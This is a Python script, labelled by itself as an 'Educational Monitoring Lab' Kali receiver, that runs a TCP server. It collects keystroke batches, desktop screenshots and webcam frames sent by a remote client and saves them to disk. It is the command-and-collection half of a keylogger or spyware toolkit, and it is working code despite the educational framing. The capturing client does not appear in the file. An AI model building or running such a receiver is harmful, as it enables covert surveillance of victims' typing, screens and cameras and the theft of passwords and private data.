import os
import socket
import struct
from datetime import datetime

HOST = "0.0.0.0"
PORT = 5000

# Create output directories for incoming data
BASE_DIR = "received_data"
SCREENSHOT_DIR = os.path.join(BASE_DIR, "screenshots")
WEBCAM_DIR = os.path.join(BASE_DIR, "webcam")
LOG_DIR = os.path.join(BASE_DIR, "logs")

for folder in [SCREENSHOT_DIR, WEBCAM_DIR, LOG_DIR]:
    os.makedirs(folder, exist_ok=True)


def receive_exact(sock, size):
    data = b""
    while len(data) < size:
        chunk = sock.recv(min(4096, size - len(data)))
        if not chunk:
            return None
        data += chunk
    return data


def log_keys(timestamp, key_data):
    # Print to console
    print(f"[{timestamp}] KEYSTROKES: {key_data}", flush=True)

    # Append to log file
    log_file_path = os.path.join(LOG_DIR, "keystrokes.txt")
    with open(log_file_path, "a", encoding="utf-8") as f:
        f.write(f"[{timestamp}] {key_data}\n")


def main():
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    server.bind((HOST, PORT))
    server.listen(5)

    print("=" * 60)
    print(" Educational Monitoring Lab - Kali Receiver Server")
    print("=" * 60)
    print(f"[*] Listening on TCP port {PORT}...")
    print(f"[*] Saving files to: ./{BASE_DIR}/")
    print()

    try:
        while True:
            conn, addr = server.accept()
            print(f"\n[+] Incoming connection from {addr[0]}:{addr[1]}")

            with conn:
                while True:
                    # 1. Read 4-byte header length
                    header = receive_exact(conn, 4)
                    if not header:
                        break

                    type_length = struct.unpack("!I", header)[0]

                    # 2. Read header type string
                    message_type_bytes = receive_exact(conn, type_length)
                    if not message_type_bytes:
                        break

                    message_type = message_type_bytes.decode("utf-8")
                    timestamp_str = datetime.now().strftime("%Y%m%d_%H%M%S_%f")[
                        :-3
                    ]
                    display_time = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

                    # ---------------------------------------------------------
                    # 1. KEYSTROKE BATCH
                    # ---------------------------------------------------------
                    if message_type == "KEY":
                        length_bytes = receive_exact(conn, 4)
                        if not length_bytes:
                            break
                        length = struct.unpack("!I", length_bytes)[0]

                        data_bytes = receive_exact(conn, length)
                        if not data_bytes:
                            break

                        keys = data_bytes.decode("utf-8")
                        log_keys(display_time, keys)

                    # ---------------------------------------------------------
                    # 2. DESKTOP SCREENSHOT (JPEG)
                    # ---------------------------------------------------------
                    elif message_type == "SCREENSHOT":
                        length_bytes = receive_exact(conn, 8)
                        if not length_bytes:
                            break
                        length = struct.unpack("!Q", length_bytes)[0]

                        image_data = receive_exact(conn, length)
                        if not image_data:
                            break

                        filename = os.path.join(
                            SCREENSHOT_DIR, f"screenshot_{timestamp_str}.jpg"
                        )
                        with open(filename, "wb") as f:
                            f.write(image_data)

                        print(
                            f"[{display_time}] Saved Desktop SS: {filename} ({len(image_data) // 1024} KB)",
                            flush=True,
                        )

                    # ---------------------------------------------------------
                    # 3. WEBCAM FRAME (JPEG)
                    # ---------------------------------------------------------
                    elif message_type == "WEBCAM":
                        length_bytes = receive_exact(conn, 8)
                        if not length_bytes:
                            break
                        length = struct.unpack("!Q", length_bytes)[0]

                        image_data = receive_exact(conn, length)
                        if not image_data:
                            break

                        filename = os.path.join(
                            WEBCAM_DIR, f"webcam_{timestamp_str}.jpg"
                        )
                        with open(filename, "wb") as f:
                            f.write(image_data)

                        print(
                            f"[{display_time}] Saved Webcam SS:  {filename} ({len(image_data) // 1024} KB)",
                            flush=True,
                        )

                    else:
                        print(f"[!] Unknown message type: {message_type}")

            print(f"[-] Client {addr[0]} disconnected. Listening for next client...")

    except KeyboardInterrupt:
        print("\n[*] Server stopping manually.")
    finally:
        server.close()


if __name__ == "__main__":
    main()